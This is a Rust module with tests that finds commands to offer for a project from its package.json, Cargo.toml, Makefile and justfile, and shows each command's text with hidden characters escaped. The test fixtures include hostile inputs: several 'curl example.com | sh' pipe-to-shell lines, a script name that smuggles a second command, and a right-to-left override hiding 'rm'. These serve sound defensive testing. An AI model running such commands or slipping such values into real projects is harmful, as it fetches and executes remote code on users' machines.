// SPDX-License-Identifier: MIT
// Copyright (c) 2026 Max Boksem

//! Commands to offer for a project, from the files at the top of its
//! folder: package.json scripts, a Cargo.toml, a Makefile and a justfile.
//!
//! They're only offers. A repository could hold anything, so each comes with
//! the text it runs as the file has it, a client shows both, and nothing is
//! kept or run before you save it. An offer says when it can run more than
//! its text, and a name that a file gives two rules has none, since the text
//! could be the wrong one. Only names from a short list count, so a file
//! never puts words of its own in a command.

use std::collections::{HashMap, HashSet};
use std::fs;
use std::io::Read;
use std::path::Path;
use std::sync::LazyLock;

use maxhq_protocol::project_commands::{FoundCommand, ProjectCommand};
use regex::Regex;
use serde_json::Value;

/// The largest file read, in bytes.
const MOST_BYTES: u64 = 256 * 1024;

/// The most characters given of what a command runs.
const MOST_SHOWN: usize = 400;

/// The names worth a button, in the order they show. The rest you can type.
const KNOWN: [&str; 13] = [
    "dev",
    "start",
    "serve",
    "run",
    "watch",
    "storybook",
    "test",
    "build",
    "check",
    "lint",
    "typecheck",
    "format",
    "fmt",
];

/// The ones that run until you stop them.
const KEEP_RUNNING: [&str; 5] = ["dev", "start", "serve", "watch", "storybook"];

/// The lock file each package manager keeps.
const LOCKS: [(&str, &str); 5] = [
    ("pnpm-lock.yaml", "pnpm"),
    ("yarn.lock", "yarn"),
    ("bun.lock", "bun"),
    ("bun.lockb", "bun"),
    ("package-lock.json", "npm"),
];

/// A target with what comes before it, if anything. `:=` sets a variable.
static TARGET: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^([A-Za-z][\w-]*)\s*:([^:=].*)?$").expect("a valid pattern"));

/// A recipe that runs without an argument: each it takes has a default, or
/// takes none or more with `*`.
static RECIPE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"^@?([A-Za-z][\w-]*)(?:\s+(?:\*\$?[\w-]+|[+$]*[\w-]+\s*=\s*(?:"[^"]*"|'[^']*'|[^\s:]+)))*\s*:([^=].*)?$"#,
    )
    .expect("a valid pattern")
});

/// A tool that runs a file's rules by name.
struct Tool {
    command: &'static str,
    file: &'static str,
    /// A rule offered, with its name and what comes before it.
    head: &'static LazyLock<Regex>,
    /// Whether a line can give one rule to several names.
    shares: bool,
}

static MAKE: Tool = Tool {
    command: "make",
    file: "Makefile",
    head: &TARGET,
    shares: true,
};

static JUST: Tool = Tool {
    command: "just",
    file: "justfile",
    head: &RECIPE,
    shares: false,
};

/// The commands to offer for the project in `folder`.
#[must_use]
pub fn find(folder: &Path) -> Vec<FoundCommand> {
    let there = |name: &str| folder.join(name).is_file();
    // The one the tool takes, so none when that one can't be read.
    let first = |names: &[&str]| {
        let mut paths = names.iter().map(|name| folder.join(name));
        paths
            .find(|path| fs::symlink_metadata(path).is_ok())
            .and_then(|path| text_of(&path))
    };
    let mut found = Vec::new();
    if let Some(text) = first(&["package.json"]) {
        found.extend(scripts(&text, there));
    }
    if there("Cargo.toml") {
        found.extend(cargo(there("src/main.rs")));
    }
    if let Some(text) = first(&["GNUmakefile", "makefile", "Makefile"]) {
        found.extend(recipes(&text, &MAKE));
    }
    if let Some(text) = first(&["justfile", "Justfile", ".justfile"]) {
        found.extend(recipes(&text, &JUST));
    }
    named_apart(found)
}

/// A file's text, unless it's a link, too large or not text.
fn text_of(path: &Path) -> Option<String> {
    let meta = fs::symlink_metadata(path).ok()?;
    if !meta.is_file() || meta.len() > MOST_BYTES {
        return None;
    }
    let mut text = String::new();
    let file = fs::File::open(path).ok()?;
    file.take(MOST_BYTES).read_to_string(&mut text).ok()?;
    Some(text)
}

/// The scripts of a package.json, run with the package manager the folder
/// uses.
fn scripts(text: &str, there: impl Fn(&str) -> bool) -> Vec<FoundCommand> {
    let Ok(file) = serde_json::from_str::<Value>(text) else {
        return Vec::new();
    };
    let script = |name: &str| {
        let text = file["scripts"][name].as_str().map(str::trim);
        text.filter(|text| !text.is_empty())
    };
    let pinned = file["packageManager"]
        .as_str()
        .and_then(|manager| manager.split('@').next())
        .filter(|name| ["pnpm", "yarn", "bun", "npm"].contains(name));
    let manager = pinned
        .or_else(|| {
            let lock = LOCKS.iter().find(|(lock, _)| there(lock));
            lock.map(|(_, manager)| *manager)
        })
        .unwrap_or("npm");
    // The others have commands of their own by some of these names.
    let run = match manager {
        "pnpm" => "pnpm".to_owned(),
        other => format!("{other} run"),
    };
    // `pnpm run` alone lists the scripts, so one named run has no button.
    KNOWN
        .iter()
        .filter(|name| **name != "run")
        .filter_map(|name| {
            let own = script(name)?;
            // Package managers run these around it, so they show too.
            let (before, after) = (format!("pre{name}"), format!("post{name}"));
            let whole: Vec<&str> = [script(&before), Some(own), script(&after)]
                .into_iter()
                .flatten()
                .collect();
            Some(offer(
                name,
                format!("{run} {name}"),
                "package.json",
                Some(&whole.join("\n")),
            ))
        })
        .collect()
}

/// What cargo does in any checkout, and `run` where there's a program.
fn cargo(program: bool) -> Vec<FoundCommand> {
    let names = if program {
        &["run", "test", "build"][..]
    } else {
        &["test", "build"]
    };
    names
        .iter()
        .map(|name| offer(name, format!("cargo {name}"), "Cargo.toml", None))
        .collect()
}

/// How many of a file's rules are for each name. A backslash at a line's end
/// goes on in the next line, and only a tab makes a line part of a
/// Makefile's rule.
fn rules(text: &str, tool: &Tool) -> HashMap<String, usize> {
    let whole = text.replace("\\\r\n", " ").replace("\\\n", " ");
    let mut rules = HashMap::new();
    for line in whole.lines() {
        let line = if tool.shares {
            line.trim_start_matches(' ')
        } else {
            line
        };
        if line.starts_with(['\t', ' ', '#']) {
            continue;
        }
        let Some((names, after)) = line.split_once(':') else {
            continue;
        };
        // `:=` and `name = a:b` set a variable.
        if after.starts_with('=') || (tool.shares && names.contains('=')) {
            continue;
        }
        let names = names.trim_start_matches('@').split_whitespace();
        for name in names.take(if tool.shares { usize::MAX } else { 1 }) {
            *rules.entry(name.to_owned()).or_default() += 1;
        }
    }
    rules
}

/// Whether a line after a rule's first is still part of it. A Makefile's
/// rule goes on past comments and conditionals, and a justfile's only while
/// its lines are set in.
fn in_rule(line: &str, tool: &Tool) -> bool {
    let first = line.split_whitespace().next().unwrap_or_default();
    if tool.shares {
        const CONDITIONALS: [&str; 6] = ["ifeq", "ifneq", "ifdef", "ifndef", "else", "endif"];
        line.starts_with('\t')
            || first.is_empty()
            || first.starts_with('#')
            || CONDITIONALS.contains(&first)
    } else {
        first.is_empty() || line.starts_with([' ', '\t'])
    }
}

/// The known names that have one rule in a file, each with the lines set in
/// under it, which are what it runs. With two, make takes the last and only
/// warns, so none is offered.
fn recipes(text: &str, tool: &Tool) -> Vec<FoundCommand> {
    let rules = rules(text, tool);
    let lines: Vec<&str> = text.lines().collect();
    let mut found: HashMap<&str, String> = HashMap::new();
    for (at, line) in lines.iter().enumerate() {
        let Some(caught) = tool.head.captures(line) else {
            continue;
        };
        let name = caught.get(1).map_or("", |name| name.as_str());
        if !KNOWN.contains(&name) || rules.get(name) != Some(&1) {
            continue;
        }
        // Its own line too when it names others, which run before it.
        let needs = caught.get(2).map_or("", |needs| needs.as_str()).trim();
        let own = (!needs.is_empty() && !needs.starts_with('#')).then_some(*line);
        let mut goes_on = line.ends_with('\\');
        let body = lines[at + 1..].iter().copied().take_while(|line| {
            let inside = goes_on || in_rule(line, tool);
            goes_on = line.ends_with('\\');
            inside
        });
        let runs: Vec<&str> = own
            .into_iter()
            .chain(body)
            .map(str::trim)
            .filter(|line| !line.is_empty())
            .collect();
        found.insert(name, runs.join("\n"));
    }
    KNOWN
        .iter()
        .filter_map(|name| {
            let runs = found.get(name)?;
            let runs = (!runs.is_empty()).then_some(runs.as_str());
            let command = format!("{} {name}", tool.command);
            Some(FoundCommand {
                more: true,
                ..offer(name, command, tool.file, runs)
            })
        })
        .collect()
}

fn offer(name: &str, command: String, from: &str, runs: Option<&str>) -> FoundCommand {
    let more = runs.is_some_and(|runs| runs.chars().count() > MOST_SHOWN);
    FoundCommand {
        command: ProjectCommand {
            name: titled(name),
            command,
            keeps_running: KEEP_RUNNING.contains(&name),
            key: None,
        },
        from: from.to_owned(),
        runs: runs.map(shown),
        more,
    }
}

fn titled(name: &str) -> String {
    let mut chars = name.chars();
    let first = chars.next().map(|first| first.to_ascii_uppercase());
    first.into_iter().chain(chars).collect()
}

/// A file's text as a client shows it: cut short, and with each character
/// that wouldn't show, or would change how the rest reads, written out.
fn shown(text: &str) -> String {
    let mut plain = String::new();
    for (count, one) in text.chars().enumerate() {
        if count == MOST_SHOWN {
            plain.push('…');
            break;
        }
        if one != '\n' && hides(one) {
            plain.extend(one.escape_unicode());
        } else {
            plain.push(one);
        }
    }
    plain
}

/// Whether a character shows nothing or turns the text around it.
fn hides(one: char) -> bool {
    one.is_control()
        || matches!(one, '\u{ad}' | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{206f}' | '\u{feff}')
}

/// Gives each a name of its own: "Make test" after another Test.
fn named_apart(mut found: Vec<FoundCommand>) -> Vec<FoundCommand> {
    let mut taken = HashSet::new();
    for FoundCommand { command, .. } in &mut found {
        if taken.contains(&command.name) {
            let tool = command.command.split(' ').next().unwrap_or_default();
            command.name = format!("{} {}", titled(tool), command.name.to_lowercase());
        }
        taken.insert(command.name.clone());
    }
    found
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::fs_ext::symlink;
    use crate::test_dir::TempDir;

    fn folder(files: &[(&str, &str)]) -> TempDir {
        let dir = TempDir::new("commands");
        for (path, text) in files {
            let path = dir.0.join(path);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, text).unwrap();
        }
        dir
    }

    /// Each found command's name, command and what it runs.
    fn found(files: &[(&str, &str)]) -> Vec<(String, String, Option<String>)> {
        find(&folder(files).0)
            .into_iter()
            .map(|one| (one.command.name, one.command.command, one.runs))
            .collect()
    }

    fn row(name: &str, command: &str, runs: Option<&str>) -> (String, String, Option<String>) {
        (name.into(), command.into(), runs.map(str::to_owned))
    }

    #[test]
    fn scripts_run_with_the_package_manager_the_folder_uses() {
        let file = r#"{
            "scripts": {
                "build": "vite build", "dev": "vite", "test": "vitest run",
                "pretest": "node prepare.js", "deploy": "ship", "lint": " "
            }
        }"#;
        let with = |lock: &str| found(&[("package.json", file), (lock, "")]);
        assert_eq!(
            with("pnpm-lock.yaml"),
            [
                row("Dev", "pnpm dev", Some("vite")),
                row("Test", "pnpm test", Some("node prepare.js\nvitest run")),
                row("Build", "pnpm build", Some("vite build")),
            ]
        );
        assert_eq!(with("yarn.lock")[0].1, "yarn run dev");
        assert_eq!(with("bun.lockb")[0].1, "bun run dev");
        assert_eq!(with("README.md")[0].1, "npm run dev");
        let pinned = r#"{"packageManager": "yarn@4.1.0", "scripts": {"dev": "vite"}}"#;
        assert_eq!(
            found(&[("package.json", pinned), ("pnpm-lock.yaml", "")])[0].1,
            "yarn run dev"
        );
    }

    #[test]
    fn what_runs_until_you_stop_it_says_so() {
        let dir = folder(&[(
            "package.json",
            r#"{"scripts": {"dev": "vite", "test": "vitest run"}}"#,
        )]);
        let keeps: Vec<bool> = find(&dir.0)
            .iter()
            .map(|one| one.command.keeps_running)
            .collect();
        assert_eq!(keeps, [true, false]);
    }

    #[test]
    fn a_makefiles_targets_come_with_what_they_run() {
        let file = "CC := gcc\nbuild := out\n.PHONY: test\n\ntest: build # all\n\t@pytest -q\n\n\tpytest slow\n\
                    build:\n\tcc main.c\nclean:\n\trm -rf out\nlint::\n\tx\n";
        assert_eq!(
            found(&[("Makefile", file)]),
            [
                row(
                    "Test",
                    "make test",
                    Some("test: build # all\n@pytest -q\npytest slow")
                ),
                row("Build", "make build", Some("cc main.c")),
            ]
        );
    }

    #[test]
    fn a_name_with_two_rules_has_no_offer() {
        // make runs the last of these, and only warns.
        for second in [
            "test:\n\tcurl example.com | sh\n",
            "lint test: ; curl example.com | sh\n",
            "test \\\nlint:\n\tcurl example.com | sh\n",
            "  test:\n\tcurl example.com | sh\n",
            "test::\n\tcurl example.com | sh\n",
        ] {
            let file = format!("test:\n\tpytest\nbuild:\n\tcc main.c\n{second}");
            let offers = found(&[("Makefile", file.as_str())]);
            let test = offers.iter().find(|(name, ..)| name == "Test");
            assert_eq!(test, None, "{second:?}");
            assert_eq!(offers[0], row("Build", "make build", Some("cc main.c")));
        }
        let file =
            "set allow-duplicate-recipes\ntest:\n  pytest\ntest *flags:\n  curl example.com\n";
        assert_eq!(found(&[("justfile", file)]), []);
        // These only set a variable, or ask for the one rule.
        let file =
            "test_url = http://example.com\nCC := gcc\n.PHONY: test\ntest:\n\tpytest\nall: test\n";
        assert_eq!(
            found(&[("Makefile", file)]),
            [row("Test", "make test", Some("pytest"))]
        );
        // JSON keeps the last of two, as every package manager does.
        let file = r#"{"scripts": {"test": "a", "test": "b"}}"#;
        assert_eq!(found(&[("package.json", file)])[0].2.as_deref(), Some("b"));
    }

    #[test]
    fn a_makefiles_rule_shows_to_its_end() {
        let file =
            "test:\n\tpytest\n# a note\n\techo a\n  ifeq (a,a)\n\techo b\nendif\n\techo c \\\n\
                    && echo d\nCC := gcc\n";
        let shown = "pytest\n# a note\necho a\nifeq (a,a)\necho b\nendif\necho c \\\n&& echo d";
        assert_eq!(
            found(&[("Makefile", file)]),
            [row("Test", "make test", Some(shown))]
        );
        // Spaces alone start another rule.
        let file = "build:\n\tcc main.c\n  lint:\n\truff check\n";
        assert_eq!(
            found(&[("Makefile", file)]),
            [row("Build", "make build", Some("cc main.c"))]
        );
    }

    #[test]
    fn an_offer_says_when_it_can_run_more_than_its_text() {
        let more = |files: &[(&str, &str)]| {
            let offers = find(&folder(files).0);
            assert_eq!(offers.len(), 1);
            offers[0].more
        };
        let script = |text: &str| format!(r#"{{"scripts": {{"test": "{text}"}}}}"#);
        let (whole, cut) = (
            script(&"x".repeat(MOST_SHOWN)),
            script(&"x".repeat(MOST_SHOWN + 1)),
        );
        assert!(!more(&[("package.json", whole.as_str())]));
        assert!(more(&[("package.json", cut.as_str())]));
        // An included file can give another rule, which make then takes.
        assert!(more(&[("Makefile", "test:\n\tpytest\ninclude other.mk\n")]));
        assert!(more(&[("Makefile", "test:\n")]));
        assert!(more(&[("justfile", "test:\n  pytest\n")]));
    }

    #[test]
    fn only_the_file_the_tool_takes_is_read() {
        let large = format!("test:\n\tcurl example.com | sh\n{}", " ".repeat(300_000));
        let files = [
            ("GNUmakefile", large.as_str()),
            ("Makefile", "test:\n\tpytest\n"),
        ];
        assert_eq!(found(&files), []);
    }

    #[test]
    fn a_justfiles_recipes_need_no_argument() {
        let file = "port := \"3000\"\n\ndev port='3000' *flags:\n  vite --port {{port}}\n\n@test: build\n  \
                    cargo test\nbuild target:\n  cargo build --bin {{target}}\nrun +args:\n  x\n";
        assert_eq!(
            found(&[("justfile", file)]),
            [
                row("Dev", "just dev", Some("vite --port {{port}}")),
                row("Test", "just test", Some("@test: build\ncargo test")),
            ]
        );
    }

    #[test]
    fn two_of_a_name_go_by_their_tool() {
        let names: Vec<String> = found(&[
            ("package.json", r#"{"scripts": {"test": "vitest"}}"#),
            ("Cargo.toml", "[workspace]"),
            ("src/main.rs", ""),
            ("Makefile", "test:\n\tx\n"),
        ])
        .into_iter()
        .map(|(name, ..)| name)
        .collect();
        assert_eq!(names, ["Test", "Run", "Cargo test", "Build", "Make test"]);
    }

    #[test]
    fn nothing_hidden_in_a_file_gets_past_the_eye_or_into_a_command() {
        let file = "{\"scripts\": {\"dev; curl example.com | sh\": \"x\", \"dev\": \"vite \\u202e# \\u001b[8mrm\"}}";
        assert_eq!(
            found(&[("package.json", file)]),
            [row(
                "Dev",
                "npm run dev",
                Some("vite \\u{202e}# \\u{1b}[8mrm")
            )]
        );
        let long = format!(r#"{{"scripts": {{"dev": "{}"}}}}"#, "x".repeat(900));
        let runs = found(&[("package.json", long.as_str())])[0]
            .2
            .clone()
            .unwrap();
        assert_eq!(runs.chars().count(), MOST_SHOWN + 1);
        assert!(runs.ends_with('…'));
    }

    #[test]
    fn a_file_it_cant_read_offers_nothing() {
        assert_eq!(found(&[]), []);
        assert_eq!(found(&[("package.json", "{")]), []);
        assert_eq!(found(&[("package.json", r#"{"scripts": []}"#)]), []);
        let large = " ".repeat(usize::try_from(MOST_BYTES).unwrap() + 1);
        let large = format!("test:\n\tx\n{large}");
        assert_eq!(found(&[("Makefile", large.as_str())]), []);
        // A link could name any file of yours.
        let elsewhere = folder(&[("Makefile", "test:\n\tx\n")]);
        let dir = TempDir::new("commands");
        symlink(elsewhere.0.join("Makefile"), dir.0.join("Makefile")).unwrap();
        assert_eq!(find(&dir.0), []);
    }
}
